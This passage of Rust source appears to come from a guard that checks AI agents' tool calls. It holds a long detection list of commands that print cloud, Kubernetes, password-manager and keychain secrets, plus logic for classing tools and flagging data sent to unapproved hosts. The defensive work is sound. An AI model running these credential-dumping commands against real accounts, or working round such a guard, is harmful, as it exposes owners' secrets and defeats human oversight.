    prints("aws", &["secretsmanager", "*get-secret-value"]),
    prints_with("aws", &["ssm", "get-parameter*"], &["--with-decryption"]),
    prints("aws", &["sts", "get-session-token"]),
    prints("aws", &["sts", "get-federation-token"]),
    prints("aws", &["sts", "assume-role*"]),
    prints("aws", &["sso", "get-role-credentials"]),
    prints("aws", &["ecr*", "get-login*"]),
    prints("aws", &["ecr*", "get-authorization-token"]),
    prints("aws", &["codeartifact", "get-authorization-token"]),
    prints("aws", &["iam", "create-access-key"]),
    prints("aws", &["rds", "generate-db-auth-token"]),
    prints("aws", &["eks", "get-token"]),
    prints("az", &["account", "get-access-token"]),
    prints("az", &["keyvault", "secret", "show"]),
    prints("az", &["storage", "account", "keys", "list"]),
    prints("az", &["storage", "account", "show-connection-string"]),
    prints("az", &["acr", "credential", "show"]),
    prints("az", &["cosmosdb", "keys", "list"]),
    prints("az", &["ad", "sp", "create-for-rbac"]),
    prints("az", &["ad", "sp|app", "credential", "reset"]),
    prints("doctl", &["auth", "token"]),
    prints("heroku", &["auth:token"]),
    prints("heroku", &["config:get", "{variable}"]),
    prints("heroku", &["config"]),
    prints("fly|flyctl", &["auth", "token"]),
    prints("netlify", &["env:get", "{variable}"]),
    prints("databricks", &["auth", "token"]),
    // Kubernetes.
    prints_with("kubectl|oc", &["get", "secret*"], KUBE_OUTPUT),
    prints_with("kubectl|oc", &["get", "*,secret*"], KUBE_OUTPUT),
    prints_with("kubectl|oc", &["config", "view"], &["--raw", "--raw=true"]),
    prints("kubectl|oc", &["create", "token"]),
    prints_with(
        "oc",
        &["whoami"],
        &["-t", "--show-token", "--show-token=true"],
    ),
    prints_with("oc", &["extract", "secret*"], &["--to=-"]),
    prints("argocd", &["admin", "initial-password"]),
    // Secret managers.
    prints("vault|bao", &["kv", "get"]),
    prints_unless(
        "vault|bao",
        &["read"],
        &["sys/*", "auth/*", "*/config", "*/config/*", "*/roles/*"],
    ),
    prints("vault|bao", &["print", "token"]),
    prints("vault|bao", &["token", "create"]),
    prints("op", &["read"]),
    prints_with(
        "op",
        &["item", "get"],
        &["--reveal", "--format=json", "--otp"],
    ),
    prints("bw", &["get", "password|totp|notes|item"]),
    prints("bw", &["list", "items"]),
    prints_with("bw", &["unlock|login"], &["--raw"]),
    prints("rbw", &["get"]),
    prints_unless("lpass", &["show"], &["-c", "--clip"]),
    prints_unless(
        "pass|gopass|passage",
        &["show|grep"],
        &["-c", "--clip", "--clip=*"],
    ),
    prints_unless(
        "pass|gopass|passage",
        &["*/*"],
        // The other subcommands.
        &[
            "-c", "--clip", "ls", "list", "find", "search", "insert", "add", "edit", "rm",
            "remove", "delete", "mv", "rename", "cp", "copy", "git", "init", "generate", "show",
            "grep", "otp", "sync", "clone",
        ],
    ),
    prints_with(
        "keepassxc-cli",
        &["show"],
        &["-s", "--show-protected", "-a=*"],
    ),
    prints_unless(
        "doppler",
        &["secrets"],
        &["--only-names", "set", "delete", "upload"],
    ),
    prints("infisical", &["secrets"]),
    prints("infisical", &["export"]),
    prints("chamber", &["read|export"]),
    prints_with("sops", &[], &["-d", "--decrypt"]),
    prints("sops", &["decrypt"]),
    prints("ansible-vault", &["view"]),
    prints("credstash", &["get|getall"]),
    prints_with("pulumi", &["config|stack"], &["--show-secrets"]),
    prints("terraform|tofu", &["output", "{variable}"]),
    // Key stores of the operating system.
    prints_with(
        "security",
        &["find-*-password"],
        // `-w` the password alone, `-g` next to the item.
        &["-w", "-g", "-w?", "-g?", "-?w", "-?g"],
    ),
    prints_with("security", &["dump-keychain"], &["-d"]),
    prints("secret-tool", &["lookup|search"]),
    prints("keyring", &["get"]),
    prints_with("kwallet-query", &[], &["-r=*", "--read-password=*"]),
    prints_with("get-secret", &[], &["-asplaintext"]),
    prints_with("get-azkeyvaultsecret", &[], &["-asplaintext"]),
    prints("launchctl", &["getenv", "{variable}"]),
    // Package registries, keys.
    prints("npm", &["token", "create"]),
    prints("npm|pnpm|yarn", &["config", "get", "*authtoken"]),
    prints_with(
        "gpg|gpg2",
        &[],
        &["--export-secret-keys", "--export-secret-subkeys"],
    ),
    prints("wg", &["showconf"]),
];

/// ASCII-case-insensitive glob match: `*` any run, `?` one character.
pub fn tool_glob_match(pattern: &str, name: &str) -> bool {
    let p: Vec<char> = pattern.chars().map(|c| c.to_ascii_lowercase()).collect();
    let n: Vec<char> = name.chars().map(|c| c.to_ascii_lowercase()).collect();
    let (mut pi, mut ni) = (0, 0);
    let mut star: Option<(usize, usize)> = None;
    while ni < n.len() {
        if pi < p.len() && (p[pi] == '?' || p[pi] == n[ni]) {
            pi += 1;
            ni += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star = Some((pi, ni));
            pi += 1;
        } else if let Some((sp, sn)) = star {
            pi = sp + 1;
            ni = sn + 1;
            star = Some((sp, sn + 1));
        } else {
            return false;
        }
    }
    p[pi..].iter().all(|&c| c == '*')
}

/// `name` in snake_case, whatever its naming style: a camelCase or
/// PascalCase word boundary (`WebFetch`, `getURL`, `HTTPGet`) and every run
/// of characters other than letters, digits, `*` and `?` (`-`, `.`, `/`,
/// `:`, `__`, spaces) become one `_`; letters are lower-cased; leading and
/// trailing separators are dropped. The glob characters `*` and `?` are
/// kept, so a pattern converts the same way as a name.
pub fn snake_tool_name(name: &str) -> String {
    let chars: Vec<char> = name.chars().collect();
    let mut out = String::with_capacity(name.len() + 4);
    let mut sep = false;
    for (i, &c) in chars.iter().enumerate() {
        if !(c.is_alphanumeric() || c == '*' || c == '?') {
            sep = true;
            continue;
        }
        let prev = i.checked_sub(1).map(|j| chars[j]);
        let boundary = c.is_uppercase()
            && prev.is_some_and(|p| {
                p.is_lowercase()
                    || p.is_numeric()
                    || (p.is_uppercase() && chars.get(i + 1).is_some_and(|n| n.is_lowercase()))
            });
        if (sep || boundary) && !out.is_empty() {
            out.push('_');
        }
        sep = false;
        out.extend(c.to_lowercase());
    }
    out
}

/// The tool's own name inside a namespaced name: the part after the last
/// `__`, `.`, `/` or `:` (`mcp__github__get_file_contents`,
/// `functions.read_file`, `server/tool`). `None` when the name has no
/// namespace.
fn namespace_leaf(name: &str) -> Option<&str> {
    let cut = [
        name.rfind("__").map(|i| i + 2),
        name.rfind(['.', '/', ':']).map(|i| i + 1),
    ]
    .into_iter()
    .flatten()
    .max()?;
    let leaf = name[cut..].trim_start_matches('_');
    (!leaf.is_empty()).then_some(leaf)
}

/// The forms of a tool name that class patterns are matched against.
struct NameForms<'a> {
    raw: &'a str,
    snake: String,
    leaf: Option<String>,
}

impl<'a> NameForms<'a> {
    fn new(raw: &'a str) -> Self {
        Self {
            raw,
            snake: snake_tool_name(raw),
            leaf: namespace_leaf(raw).map(snake_tool_name),
        }
    }

    /// `pattern` matches the name as written, its snake_case form or the
    /// snake_case form of its namespace leaf. `snake` is the snake_case
    /// form of `pattern`.
    fn matches(&self, pattern: &str, snake: &str) -> bool {
        tool_glob_match(pattern, self.raw)
            || tool_glob_match(snake, &self.snake)
            || self
                .leaf
                .as_deref()
                .is_some_and(|l| tool_glob_match(snake, l))
    }
}

/// Matches a tool-name pattern independently of the naming style: `pattern`
/// matches `name` when it matches the name as written
/// ([`tool_glob_match`]), or its snake_case form matches the snake_case form
/// of the name or of the name's namespace leaf ([`snake_tool_name`];
/// `web_fetch` matches `WebFetch`, `web-fetch`, `web.fetch` and
/// `mcp__web__web_fetch`).
pub fn tool_name_match(pattern: &str, name: &str) -> bool {
    NameForms::new(name).matches(pattern, &snake_tool_name(pattern))
}

/// One entry of `approved_transfer_hosts` (`ToolGuardConfig`): a host,
/// every subdomain of one (`*.example.com`), an optional port and an
/// optional path prefix of whole segments (`github.com/acme`,
/// `git.example.com:2222/team`). A scheme and user information are
/// ignored, as the destinations it is compared with come in many forms
/// (`https://`, `ssh://`, `git@host:path`, `s3://bucket/key`).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TransferDestination {
    /// Lower-case, without a trailing dot; for `*.example.com`,
    /// `example.com`.
    host: String,
    any_subdomain: bool,
    port: Option<u16>,
    /// Lower-case segments, the last one without `.git`.
    path: Vec<String>,
}

impl TransferDestination {
    /// Parses an entry; the error says what is wrong with it.
    pub fn parse(entry: &str) -> Result<Self, &'static str> {
        let e = entry.trim();
        if e.is_empty() {
            return Err("must not be empty");
        }
        if e.len() > 256 {
            return Err("is longer than 256 bytes");
        }
        if e.chars().any(|c| c.is_control() || c.is_whitespace()) {
            return Err("must not contain blanks or control characters");
        }
        if e.contains(['?', '#', '\\']) {
            return Err("must be a host with an optional port and path, without a query");
        }
        let e = e.split_once("://").map_or(e, |(_, rest)| rest);
        let (authority, path) = e.split_once('/').unwrap_or((e, ""));
        let authority = authority.rsplit('@').next().unwrap_or(authority);
        let (host, port) = split_port(authority).ok_or("has a port that is not a number")?;
        let host = host.trim_end_matches('.').to_ascii_lowercase();
        let (host, any_subdomain) = match host.strip_prefix("*.") {
            Some(h) => (h.to_string(), true),
            None => (host, false),
        };
        if host.is_empty() || host.contains('*') || !host.contains(|c: char| c.is_alphanumeric()) {
            return Err("must name a host (a leading `*.` stands for its subdomains)");
        }
        // `*.com` would stand for every host of a top-level domain.
        if any_subdomain && !host.contains('.') {
            return Err(
                "must name a domain of two labels or more after a leading `*.` \
                 (`*.example.com`, not `*.com`)",
            );
        }
        let path = path_segments(path).ok_or("must not have `.` or `..` path segments")?;
        Ok(Self {
            host,
            any_subdomain,
            port,
            path,
        })
    }

    /// Whether a destination on `host`, at `port` (`None`: not given) and
    /// below `path` (`/`-separated) is covered by the entry. A path with
    /// `.` or `..` segments is covered only by an entry without a path.
    pub fn covers(&self, host: &str, port: Option<u16>, path: &str) -> bool {
        let host = host.trim_end_matches('.').to_ascii_lowercase();
        let host_ok = if self.any_subdomain {
            host.strip_suffix(&self.host)
                .is_some_and(|sub| sub.len() > 1 && sub.ends_with('.'))
        } else {
            host == self.host
        };
        if !host_ok || self.port.is_some_and(|p| port != Some(p)) {
            return false;
        }
        if self.path.is_empty() {
            return true;
        }
        let Some(segs) = path_segments(path) else {
            return false;
        };
        segs.len() >= self.path.len() && segs[..self.path.len()] == self.path[..]
    }
}

/// Domains below which anyone may have a host: second-level domains of
/// countries, and the domains of hosting, storage and tunnel services. An
/// entry `*.DOMAIN` of one of them covers hosts of others
/// ([`ToolGuardConfig::warnings`]).
const SHARED_DOMAINS: &[&str] = &[
    "co.uk",
    "org.uk",
    "ac.uk",
    "com.au",
    "net.au",
    "co.nz",
    "co.jp",
    "ne.jp",
    "or.jp",
    "co.kr",
    "or.kr",
    "ne.kr",
    "re.kr",
    "pe.kr",
    "com.cn",
    "net.cn",
    "com.tw",
    "com.hk",
    "com.sg",
    "co.in",
    "com.br",
    "com.mx",
    "co.za",
    "github.io",
    "githubusercontent.com",
    "gitlab.io",
    "pages.dev",
    "workers.dev",
    "vercel.app",
    "netlify.app",
    "herokuapp.com",
    "fly.dev",
    "onrender.com",
    "web.app",
    "firebaseapp.com",
    "appspot.com",
    "azurewebsites.net",
    "blob.core.windows.net",
    "cloudfront.net",
    "amazonaws.com",
    "s3.amazonaws.com",
    "storage.googleapis.com",
    "ngrok.io",
    "ngrok-free.app",
    "ngrok.app",
    "trycloudflare.com",
    "loca.lt",
    "glitch.me",
    "repl.co",
    "replit.dev",
];

/// `host:port`, `[v6]:port`, `host`: the host and the port; `None`: the
/// port is no number.
fn split_port(authority: &str) -> Option<(&str, Option<u16>)> {
    let (host, port) = match authority.strip_prefix('[') {
        Some(rest) => {
            let (h, after) = rest.split_once(']')?;
            (h, after.strip_prefix(':'))
        }
        None => match authority.rsplit_once(':') {
            Some((h, p)) => (h, Some(p)),
            None => (authority, None),
        },
    };
    match port {
        Some(p) => Some((host, Some(p.parse().ok()?))),
        None => Some((host, None)),
    }
}

/// The lower-case segments of a path, the last one without `.git`;
/// `None` when one is `.` or `..`.
fn path_segments(path: &str) -> Option<Vec<String>> {
    let mut segs = Vec::new();
    for s in path.split('/').filter(|s| !s.is_empty()) {
        if s == "." || s == ".." {
            return None;
        }
        segs.push(s.to_ascii_lowercase());
    }
    if let Some(last) = segs.last_mut() {
        if let Some(stem) = last.strip_suffix(".git").filter(|s| !s.is_empty()) {
            *last = stem.to_string();
        }
    }
    Some(segs)
}

/// Operator patterns, written in any naming style.
fn any_match<S: AsRef<str>>(patterns: &[S], name: &NameForms) -> bool {
    patterns
        .iter()
        .any(|p| name.matches(p.as_ref(), &snake_tool_name(p.as_ref())))
}

/// Built-in patterns: already in snake_case (a test checks it).
fn any_builtin(patterns: &[&str], name: &NameForms) -> bool {
    patterns.iter().any(|p| name.matches(p, p))
}

impl Default for ToolGuardConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            undeclared_tool_calls: GuardAction::Block,
            invalid_arguments: GuardAction::Alert,
            private_url_arguments: GuardAction::Alert,
            injection_arguments: GuardAction::Alert,
            option_injection: GuardAction::Alert,
            max_tool_calls_per_response: d_max_calls(),
            max_tool_calls_action: GuardAction::Block,
            require_declared_tools: false,
            max_tool_rounds: d_max_rounds(),
            max_tool_rounds_action: GuardAction::Alert,
            max_tools_declared: d_max_tools(),
            duplicate_tool_names: GuardAction::Block,
            confusable_tool_names: GuardAction::Block,
            definition_change: GuardAction::Alert,
            pinned: Vec::new(),
            decoy_tool: false,
            private_data_tools: Vec::new(),
            external_comm_tools: Vec::new(),
            untrusted_input_tools: Vec::new(),
            capability_heuristics: true,
            credential_files_private: true,
            lethal_trifecta: GuardAction::Block,
            tainted_external_calls: GuardAction::Alert,
            sensitive_attributes: GuardAction::Alert,
            sensitive_attributes_allowed_tools: Vec::new(),
            config_write_guard: ConfigWriteGuardConfig::default(),
            repository_private: true,
            approved_transfer_hosts: Vec::new(),
            unapproved_remote: GuardAction::Alert,
            packages: PackageTrustConfig::default(),
        }
    }
}

fn d_true() -> bool {
    true
}
fn d_block() -> GuardAction {
    GuardAction::Block
}
fn d_alert() -> GuardAction {
    GuardAction::Alert
}
fn d_off() -> GuardAction {
    GuardAction::Off
}
/// Agents read many files in parallel; a runaway loop emits far more.
fn d_max_calls() -> u32 {
    64
}
fn d_max_rounds() -> u32 {
    500
}
fn d_max_tools() -> u32 {
    128
}

impl ToolGuardConfig {
    /// Capability classes of `name`: from the operator lists when any of
    /// them names the tool, else from the built-in heuristics (if on).
    ///
    /// Names and patterns are compared independently of their naming style
    /// ([`tool_name_match`]): `WebFetch`, `web-fetch`, `webFetch` and
    /// `mcp__web__web_fetch` get the classes of `web_fetch`.
    pub fn tool_capabilities(&self, name: &str) -> ToolCapabilities {
        let name = NameForms::new(name);
        let op = ToolCapabilities {
            private_data: any_match(&self.private_data_tools, &name),
            external_comm: any_match(&self.external_comm_tools, &name),
            untrusted_input: any_match(&self.untrusted_input_tools, &name),
        };
        if op.any() || !self.capability_heuristics {
            return op;
        }
        ToolCapabilities {
            private_data: any_builtin(HEURISTIC_PRIVATE_DATA_TOOLS, &name),
            external_comm: any_builtin(HEURISTIC_EXTERNAL_COMM_TOOLS, &name),
            untrusted_input: any_builtin(HEURISTIC_UNTRUSTED_INPUT_TOOLS, &name),
        }
    }

    /// The entries of `approved_transfer_hosts` that parse (validation
    /// refuses a configuration with one that does not).
    pub fn approved_transfer_destinations(&self) -> Vec<TransferDestination> {
        let parsed = self.approved_transfer_hosts.iter();
        parsed
            .filter_map(|d| TransferDestination::parse(d).ok())
            .collect()
    }

    /// Fatal configuration errors for this section.
    pub fn validate(&self) -> Vec<String> {
        let mut e = Vec::new();
        for (key, list) in [
            ("private_data_tools", &self.private_data_tools),
            ("external_comm_tools", &self.external_comm_tools),
            ("untrusted_input_tools", &self.untrusted_input_tools),
            (
                "sensitive_attributes_allowed_tools",
                &self.sensitive_attributes_allowed_tools,
            ),
        ] {
            for p in list {
                let ok = !p.is_empty()
                    && p.chars().any(|c| c != '*')
                    && p.chars()
                        .all(|c| c.is_ascii_alphanumeric() || "_-.:*?".contains(c));
                if !ok {
                    e.push(format!(
                        "tool_guard.{key}: {p:?} must be a non-empty tool name or glob \
                         ([A-Za-z0-9_.:-] plus * and ?, not only *)"
                    ));
                }
            }
        }
        for (key, list) in [
            ("extra_patterns", &self.config_write_guard.extra_patterns),
            ("allow_patterns", &self.config_write_guard.allow_patterns),
        ] {
            for p in list {
                if let Some(why) = bad_path_pattern(p) {
                    e.push(format!("tool_guard.config_write_guard.{key}: {p:?} {why}"));
                }
            }
        }
        for d in &self.approved_transfer_hosts {
            if let Err(why) = TransferDestination::parse(d) {
                e.push(format!("tool_guard.approved_transfer_hosts: {d:?} {why}"));
            }
        }
        for (key, list) in self.packages.allowed.lists() {
            for p in list {
                if let Some(why) = bad_package_pattern(p) {
                    e.push(format!("tool_guard.packages.allowed.{key}: {p:?} {why}"));
                }
            }
        }
        for d in &self.packages.approved_sources {
            if let Err(why) = TransferDestination::parse(d) {
                e.push(format!("tool_guard.packages.approved_sources: {d:?} {why}"));
            }
        }
        if self.packages.answers == GuardAction::Block {
            e.push(
                "tool_guard.packages.answers: alert or off (an answer is not blocked)".to_string(),
            );
        }
        for p in &self.pinned {
            if p.sha256.len() != 64 || !p.sha256.bytes().all(|b| b.is_ascii_hexdigit()) {
                e.push(format!(
                    "tool_guard.pinned[{}].sha256 must be 64 hex chars",
                    p.name
                ));
            }
        }
        e
    }

    /// Non-fatal warnings for this section.
    pub fn warnings(&self) -> Vec<String> {
        let mut w = Vec::new();
        let flow_on = self.lethal_trifecta != GuardAction::Off
            || self.tainted_external_calls != GuardAction::Off;
        if self.enabled
            && flow_on
            && !self.capability_heuristics
            && self.external_comm_tools.is_empty()
        {
            // A call that sends the credentials it reads is judged whatever
            // its tool is classed as.
            let sends = self.credential_files_private && self.lethal_trifecta != GuardAction::Off;
            let rest = if sends {
                "they fire only for a call that itself sends the credentials it reads"
            } else {
                "they never fire"
            };
            w.push(format!(
                "tool_guard: lethal_trifecta/tainted_external_calls are on but no tool is \
                 classed external (external_comm_tools is empty and capability_heuristics \
                 is off); {rest}"
            ));
        }
        if self.enabled
            && self.approved_transfer_hosts.is_empty()
            && self.unapproved_remote == GuardAction::Block
        {
            w.push(
                "tool_guard.unapproved_remote: approved_transfer_hosts is empty, so it never fires"
                    .to_string(),
            );
        }
        // `*.github.io`: the hosts of anyone.
        for (key, list) in [
            ("approved_transfer_hosts", &self.approved_transfer_hosts),
            ("packages.approved_sources", &self.packages.approved_sources),
        ] {
            for e in list {
                let shared = TransferDestination::parse(e)
                    .is_ok_and(|d| d.any_subdomain && SHARED_DOMAINS.contains(&d.host.as_str()));
                if shared {
                    w.push(format!(
                        "tool_guard.{key}: {e:?} covers the hosts of anyone below a shared \
                         domain; name the hosts (or a path: github.com/acme)"
                    ));
                }
            }
        }
        let c = &self.config_write_guard;
        if self.enabled
            && c.action == GuardAction::Off
            && (!c.extra_patterns.is_empty()
                || !c.allow_patterns.is_empty()
                || c.routine_action != GuardAction::Alert)
        {
            w.push(
                "tool_guard.config_write_guard: action is off, its patterns are unused".to_string(),
            );
        }
        let p = &self.packages;
        let names_off = p.typosquat == GuardAction::Off && p.require_known == GuardAction::Off;
        if self.enabled && names_off && !p.allowed.is_empty() {
            w.push(
                "tool_guard.packages: typosquat and require_known are off, allowed is unused"
                    .to_string(),
            );
        }
        if self.enabled && p.source == GuardAction::Off && !p.approved_sources.is_empty() {
            w.push("tool_guard.packages: source is off, approved_sources is unused".to_string());
        }
        w
    }
}

/// Why `p` is not a usable path pattern (`None` = fine). Wildcard-only
/// patterns are rejected: as `allow_patterns` they would disable the guard,
/// as `extra_patterns` they would block every write.
fn bad_path_pattern(p: &str) -> Option<&'static str> {
    if p.trim().is_empty() {
        return Some("must not be empty");
    }
    if p.len() > 256 {
        return Some("is longer than 256 bytes");
    }
    if p.chars().any(char::is_control) {
        return Some("must not contain control characters");
    }
    if !p
        .chars()
        .any(|c| !matches!(c, '*' | '?' | '/' | '\\' | '.'))
    {
        return Some("must contain a literal name, not only wildcards");
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn glob() {
        assert!(tool_glob_match("send_*", "send_email"));
        assert!(tool_glob_match("SEND_*", "Send_Email"));
        assert!(tool_glob_match("*webhook*", "post_webhook_v2"));
        assert!(tool_glob_match("db_?uery", "db_query"));
        assert!(tool_glob_match("fetch", "fetch"));
        assert!(!tool_glob_match("fetch", "fetcher"));
        assert!(!tool_glob_match("send_*", "resend_email"));
        assert!(tool_glob_match("a*b*c", "axxbyyc"));
        assert!(!tool_glob_match("a*b*c", "axxbyy"));
    }

    #[test]
    fn snake_case_forms_of_tool_names() {
        for (name, snake) in [
            ("WebFetch", "web_fetch"),
            ("webFetch", "web_fetch"),
            ("web-fetch", "web_fetch"),
            ("web.fetch", "web_fetch"),
            ("WEB_FETCH", "web_fetch"),
            ("getURL", "get_url"),
            ("HTTPGet", "http_get"),
            ("NotebookEdit", "notebook_edit"),
            ("S3Upload", "s3_upload"),
            (
                "mcp__github__get_file_contents",
                "mcp_github_get_file_contents",
            ),
            ("_private__x_", "private_x"),
            ("Send*", "send*"),
            ("*_query", "*_query"),
            ("db_?uery", "db_?uery"),
        ] {
            assert_eq!(snake_tool_name(name), snake, "{name}");
        }
        assert_eq!(
            namespace_leaf("mcp__github__get_file_contents"),
            Some("get_file_contents")
        );
        assert_eq!(namespace_leaf("functions.ReadFile"), Some("ReadFile"));
        assert_eq!(namespace_leaf("server/tool"), Some("tool"));
        assert_eq!(namespace_leaf("send_email"), None);
        assert_eq!(namespace_leaf("x__"), None);
        // The built-in patterns are written in their snake_case form.
        for p in HEURISTIC_PRIVATE_DATA_TOOLS
            .iter()
            .chain(HEURISTIC_EXTERNAL_COMM_TOOLS)
            .chain(HEURISTIC_UNTRUSTED_INPUT_TOOLS)
        {
            assert_eq!(snake_tool_name(p), *p);
        }
    }

    /// `snake` written in other naming styles.
    fn styles(snake: &str) -> Vec<String> {
        let words: Vec<&str> = snake.split('_').collect();
        let cap = |w: &str| {
            let mut c = w.chars();
            c.next()
                .map(|f| f.to_ascii_uppercase().to_string() + c.as_str())
                .unwrap_or_default()
        };
        let pascal: String = words.iter().map(|w| cap(w)).collect();
        let camel = words[0].to_string() + &words[1..].iter().map(|w| cap(w)).collect::<String>();
        vec![
            pascal.clone(),
            camel,
            words.join("-"),
            words.join("."),
            snake.to_ascii_uppercase(),
            format!("mcp__server__{snake}"),
            format!("mcp__server__{pascal}"),
            format!("functions.{pascal}"),
            format!("tools/{}", words.join("-")),
        ]
    }

    #[test]
    fn classes_do_not_depend_on_the_naming_style() {
        let c = ToolGuardConfig::default();
        let names = [
            "web_fetch",
            "web_search",
            "send_email",
            "post_message",
            "upload_file",
            "http_request",
            "fetch_url",
            "open_url",
            "browser_navigate",
            "read_file",
            "get_file_contents",
            "db_query",
            "run_query",
            "read_email",
            "list_emails",
            "get_customer",
            "crm_lookup",
            "google_search",
            "scrape_page",
            "retrieve_documents",
            "rag_search",
            "slack_webhook",
            "get_weather",
            "edit_file",
            "run_tests",
        ];
        for n in names {
            let want = c.tool_capabilities(n);
            for v in styles(n) {
                assert_eq!(c.tool_capabilities(&v), want, "{v} vs {n}");
            }
        }
        // Operator lists are matched the same way.
        let op = ToolGuardConfig {
            private_data_tools: vec!["crm_*".into()],
            external_comm_tools: vec!["NotifyPartner".into()],
            ..Default::default()
        };
        for v in styles("crm_lookup") {
            assert_eq!(
                op.tool_capabilities(&v),
                ToolCapabilities {
                    private_data: true,
                    ..Default::default()
                },
                "{v}"
            );
        }
        for v in styles("notify_partner") {
            assert!(op.tool_capabilities(&v).external_comm, "{v}");
        }
        assert!(tool_name_match("web_fetch", "WebFetch"));
        assert!(tool_name_match(
            "browse*",
            "mcp__playwright__BrowserNavigate"
        ));
        assert!(!tool_name_match("fetch", "Prefetch"));
        assert!(!tool_name_match("send_*", "ResendEmail"));
    }

    #[test]
    fn classes_of_common_agent_tool_names() {
        let c = ToolGuardConfig::default();
        let caps = |n: &str| {
            let k = c.tool_capabilities(n);
            (k.private_data, k.external_comm, k.untrusted_input)
        };
        // Claude Code.
        assert_eq!(caps("WebFetch"), (false, true, true));
        assert_eq!(caps("WebSearch"), (false, false, true));
        // Local work: a generic file read is not classed private data (see
        // HEURISTIC_PRIVATE_DATA_TOOLS); neither are edits, shells, tasks.
        for n in [
            "Read",
            "Write",
            "Edit",
            "MultiEdit",
            "NotebookEdit",
            "Bash",
            "BashOutput",
            "Glob",
            "Grep",
            "LS",
            "Task",
            "TodoWrite",
            "KillShell",
        ] {
            assert_eq!(caps(n), (false, false, false), "{n}");
        }
        // Codex CLI.
        for n in [
            "shell",
            "exec_command",
            "apply_patch",
            "update_plan",
            "view_image",
        ] {
            assert_eq!(caps(n), (false, false, false), "{n}");
        }
        assert_eq!(caps("web_search"), (false, false, true));
        // OpenHands.
        for n in [
            "execute_bash",
            "str_replace_editor",
            "execute_ipython_cell",
            "think",
            "finish",
        ] {
            assert_eq!(caps(n), (false, false, false), "{n}");
        }
        assert_eq!(caps("browser"), (false, true, true));
        // MCP servers in Claude Code / Codex / Cursor naming.
        assert_eq!(caps("mcp__fetch__fetch"), (false, true, true));
        assert_eq!(caps("mcp__postgres__query"), (true, false, false));
        assert_eq!(caps("mcp__slack__SendMessage"), (false, true, false));
        assert_eq!(caps("mcp__github__get_file_contents"), (true, false, false));
    }

    #[test]
    fn heuristics_and_operator_precedence() {
        let mut c = ToolGuardConfig::default();
        let caps = c.tool_capabilities("send_email");
        assert!(caps.external_comm && !caps.private_data && !caps.untrusted_input);
        assert!(c.tool_capabilities("web_fetch").untrusted_input);
        assert!(c.tool_capabilities("web_fetch").external_comm);
        assert!(c.tool_capabilities("db_query").private_data);
        assert!(!c.tool_capabilities("get_weather").any());
        // An operator list naming the tool replaces the heuristics for it.
        c.private_data_tools = vec!["send_email".into()];
        let caps = c.tool_capabilities("send_email");
        assert!(caps.private_data && !caps.external_comm);
        // Heuristics off: only operator lists.
        c.capability_heuristics = false;
        assert!(!c.tool_capabilities("web_fetch").any());
    }

    #[test]
    fn credential_files_have_their_own_switch() {
        // On unless the operator turns it off; the name lists and
        // `capability_heuristics` are about tool names and change nothing.
        let on: ToolGuardConfig =
            serde_yaml::from_str("capability_heuristics: false\nprivate_data_tools: [read]\n")
                .unwrap();
        assert!(on.credential_files_private && ToolGuardConfig::default().credential_files_private);
        let off: ToolGuardConfig = serde_yaml::from_str("credential_files_private: false").unwrap();
        assert!(!off.credential_files_private && off.capability_heuristics);
        // Patterns are written the way they are compared.
        for p in HEURISTIC_CREDENTIAL_FILES
            .iter()
            .chain(HEURISTIC_CREDENTIAL_FILE_EXCEPTIONS)
            .chain(HEURISTIC_CREDENTIAL_DIRS)
        {
            assert_eq!(p.to_lowercase(), *p);
            assert!(bad_path_pattern(p).is_none(), "{p}");
        }
        for p in HEURISTIC_CREDENTIAL_VARIABLES
            .iter()
            .chain(HEURISTIC_CREDENTIAL_VARIABLE_EXCEPTIONS)
        {
            assert_eq!(p.to_lowercase(), *p);
        }
        for c in HEURISTIC_CREDENTIAL_COMMANDS {
            let words = c.words.iter().chain(c.options).chain(c.unless);
            assert!(words.chain([&c.program]).all(|w| *w == w.to_lowercase()));
            // A program alone would count every run of it.
            assert!(!c.words.is_empty() || !c.options.is_empty(), "{c:?}");
            assert!(c.options.iter().all(|o| o.starts_with('-')), "{c:?}");
        }
    }

    #[test]
    fn validation_and_warnings() {
        let mut c = ToolGuardConfig {
            external_comm_tools: vec!["ok_*".into(), "".into(), "*".into(), "bad name".into()],
            ..Default::default()
        };
        assert_eq!(c.validate().len(), 3);
        c.external_comm_tools.clear();
        assert!(c.warnings().is_empty());
        c.capability_heuristics = false;
        assert_eq!(c.warnings().len(), 1);
        // Without an external tool only a call that sends the credentials
        // it reads is left to judge, and with that off nothing.
        assert!(c.warnings()[0].ends_with("sends the credentials it reads"));
        c.credential_files_private = false;
        assert!(c.warnings()[0].ends_with("they never fire"));
        c.credential_files_private = true;
        c.lethal_trifecta = GuardAction::Off;
        assert!(c.warnings()[0].ends_with("they never fire"));
    }

    #[test]
    fn config_write_guard_config() {
        let c: ToolGuardConfig = serde_yaml::from_str(
            "config_write_guard:\n  action: alert\n  extra_patterns: ['deploy/', '*.secrets.yml']\n  allow_patterns: ['AGENTS.md']\n",
        )
        .unwrap();
        assert_eq!(c.config_write_guard.action, GuardAction::Alert);
        assert!(c.validate().is_empty());
        assert_eq!(
            ToolGuardConfig::default().config_write_guard.action,
            GuardAction::Block
        );
        assert_eq!(
            ToolGuardConfig::default().config_write_guard.routine_action,
            GuardAction::Alert
        );
        for bad in ["", "  ", "**", "*", "**/*", "/", "a\nb"] {
            let c = ToolGuardConfig {
                config_write_guard: ConfigWriteGuardConfig {
                    allow_patterns: vec![bad.into()],
                    ..Default::default()
                },
                ..Default::default()
            };
            assert_eq!(c.validate().len(), 1, "{bad:?}");
        }
        assert!(
            serde_yaml::from_str::<ToolGuardConfig>("config_write_guard:\n  bogus: 1\n").is_err()
        );
    }

    #[test]
    fn approved_transfer_destinations() {
        let d = |e: &str| TransferDestination::parse(e).unwrap();
        // A host covers every path and port on it.
        let host = d("git.example.com");
        assert!(host.covers("git.example.com", None, "team/app.git"));
        assert!(host.covers("GIT.example.com.", Some(2222), ""));
        assert!(!host.covers("example.com", None, ""));
        assert!(!host.covers("git.example.com.example.net", None, ""));
        // A path prefix covers whole segments; `.git` and the case of a
        // segment do not matter.
        let org = d("https://user@github.com/Acme/");
        assert!(org.covers("github.com", None, "/acme/app.git"));
        assert!(org.covers("github.com", None, "acme"));
        assert!(!org.covers("github.com", None, "acme-other/app"));
        assert!(!org.covers("github.com", None, "other/acme"));
        assert!(!org.covers("github.com", None, "acme/../other/app"));
        let repo = d("github.com/acme/app.git");
